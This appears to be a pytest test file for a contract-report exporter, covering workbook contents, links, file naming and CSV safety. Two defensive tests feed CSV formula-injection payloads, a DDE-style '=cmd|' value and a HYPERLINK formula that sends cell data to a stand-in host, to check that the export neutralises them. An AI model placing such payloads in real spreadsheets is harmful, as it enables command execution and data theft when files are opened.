from __future__ import annotations

import csv
import io
import zipfile
from datetime import date
from pathlib import Path
from xml.etree import ElementTree

import pytest

from lexnext.portfolio import (
    Cell,
    Listing,
    Portfolio,
    Row,
    Source,
    calendar_file,
    to_csv,
    to_workbook,
)
from lexnext.portfolio.report import free_name

from .samples import risks, row

TODAY = date(2026, 12, 24)
NS = {"m": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}


def pages(data: bytes) -> list[list[list[str]]]:
    archive = zipfile.ZipFile(io.BytesIO(data))
    found = []
    for number in range(1, 7):
        sheet = ElementTree.fromstring(archive.read(f"xl/worksheets/sheet{number}.xml"))
        rows = sheet.iterfind(".//m:row", NS)
        found.append([["".join(c.itertext()) for c in r.iterfind("m:c", NS)] for r in rows])
    return found


def portfolio(*rows: Row) -> Portfolio:
    return Portfolio(rows, Listing(), len(rows))


def test_every_page_says_what_it_should() -> None:
    bad = Row("bad.pdf", "failed", problems=("the file is damaged",))
    contracts, _, dates, sources, problems, _ = pages(to_workbook(portfolio(row(), bad), TODAY))
    line = dict(zip(contracts[0], contracts[1], strict=True))
    assert line["To check"] == "Largest amount"
    assert line["Governing law"] == "not found"
    assert contracts[2][:3] == ["bad.pdf", "no", "the file is damaged"]
    assert dates[1][2:5] == ["a.txt", "Due: by 30 June 2027", "found"]
    assert sources[1][5:8] == ["1.2", "4", "made on 1 May 2026"]
    assert problems[1] == ["bad.pdf", "no", "the file is damaged"]


def test_risks_have_a_page_with_a_warning_and_a_count_that_leads_there() -> None:
    copy = row("copy.txt", findings=risks(), same_as="b.txt")
    data = to_workbook(portfolio(row(), row("b.txt", findings=risks()), copy), TODAY)
    contracts, look, *_ = pages(data)
    assert [line[3] for line in contracts] == ["Worth a look", "not looked at", "1", "1"]
    assert "not legal advice" in look[0][0]
    assert [line[2] for line in look[2:]] == ["Only A is safe.", "(the same)", "No law was found."]
    assert [line[4] for line in look[2:]] == ["sure", "sure", "may be nothing"]
    assert look[2][5:] == ["4", "2", "=limited"]
    archive = zipfile.ZipFile(io.BytesIO(data))
    first = archive.read("xl/worksheets/sheet1.xml").decode()
    assert first.count("location=\"'Worth a look'!A3\"") == 2  # the copy leads there too
    second = archive.read("xl/worksheets/sheet2.xml").decode()
    assert '<autoFilter ref="A2:H5"/><mergeCells count="1"><mergeCell ref="A1:H1"/>' in second


def test_links_lead_from_the_value_to_its_words() -> None:
    archive = zipfile.ZipFile(io.BytesIO(to_workbook(portfolio(row()), TODAY)))
    text = archive.read("xl/worksheets/sheet1.xml").decode()
    assert text.count('location="Sources!A') == 3
    assert "Check: two currencies." in text


def test_csv_text_cannot_become_a_formula() -> None:
    evil = row("=cmd|x.txt", cells={"parties": Cell("@SUM(A1)", "found")})
    data = to_csv(portfolio(evil))
    (line,) = csv.DictReader(io.StringIO(data.decode("utf-8-sig")))
    assert line["File"] == "'=cmd|x.txt"
    assert line["Parties"] == "'@SUM(A1)"


@pytest.mark.parametrize("split", [",", ";", "\t", "|"])
@pytest.mark.parametrize("before", [";", "; ", "\t", "\n", ';"', "|", ";\u00a0"])
@pytest.mark.parametrize("mark", ["=", "+", "-", "@"])
def test_csv_stays_harmless_however_it_is_split(split: str, before: str, mark: str) -> None:
    evil = f'ended early{before}{mark}HYPERLINK("http://x?"&A1,"x");{mark}1'
    cells = {"parties": Cell(evil, "check", (evil,), (Source(0, 9, evil),))}
    data = to_csv(portfolio(row(f"{evil}.txt", cells=cells, problems=(evil,))))
    for line in csv.reader(io.StringIO(data.decode("utf-8-sig"), newline=""), delimiter=split):
        for cell in line:
            assert not cell.strip(' \t\r\n"\u00a0').startswith(("=", "+", "-", "@"))


def test_a_workbook_that_somebody_saved_is_kept(tmp_path: Path) -> None:
    path = tmp_path / "out.xlsx"
    assert free_name(path) == path
    path.write_bytes(to_workbook(portfolio(row()), TODAY))
    assert free_name(path) == path
    with zipfile.ZipFile(path, "a") as archive:  # Excel adds this when it saves
        archive.writestr("docProps/app.xml", "<x/>")
    assert free_name(path).name == "out (2).xlsx"


def test_an_edit_with_no_new_workbook_parts_is_kept(tmp_path: Path) -> None:
    path = tmp_path / "out.xlsx"
    original = to_workbook(portfolio(row()), TODAY)
    with zipfile.ZipFile(io.BytesIO(original)) as source, zipfile.ZipFile(path, "w") as edited:
        edited.comment = source.comment
        for name in source.namelist():
            data = source.read(name)
            if name == "xl/worksheets/sheet1.xml":
                data = data.replace(b"</worksheet>", b"<!-- personal notes --></worksheet>")
            edited.writestr(name, data)
    assert free_name(path).name == "out (2).xlsx"


def test_a_calendar_can_be_refreshed_until_somebody_changes_it(tmp_path: Path) -> None:
    path = tmp_path / "out.ics"
    original = calendar_file([], TODAY)
    path.write_bytes(original)
    assert free_name(path) == path
    path.write_bytes(original.replace(b"Contract dates", b"Personal dates"))
    assert free_name(path).name == "out (2).ics"
    path.with_name("out (2).ics").write_bytes(original)
    assert free_name(path).name == "out (2).ics"


def test_a_csv_is_never_replaced_even_if_its_contents_look_like_a_workbook(tmp_path: Path) -> None:
    path = tmp_path / "out.csv"
    path.write_bytes(to_workbook(portfolio(row()), TODAY))
    assert free_name(path).name == "out (2).csv"
